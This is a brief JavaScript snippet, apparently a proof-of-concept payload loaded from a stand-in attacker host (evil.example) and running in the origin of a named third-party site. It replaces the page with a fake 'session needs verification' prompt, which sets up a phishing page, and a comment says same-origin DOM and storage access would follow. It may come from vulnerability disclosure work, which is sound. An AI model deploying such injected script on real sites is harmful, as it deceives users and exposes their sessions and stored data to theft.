// https://evil.example/x.js — executes in the upgrades.info.plusgrade.com origin
document.title = "Plusgrade";
document.body.innerHTML = '<h1>Your session needs verification</h1>';
// arbitrary same-origin DOM/storage access and page-config driven requests follow
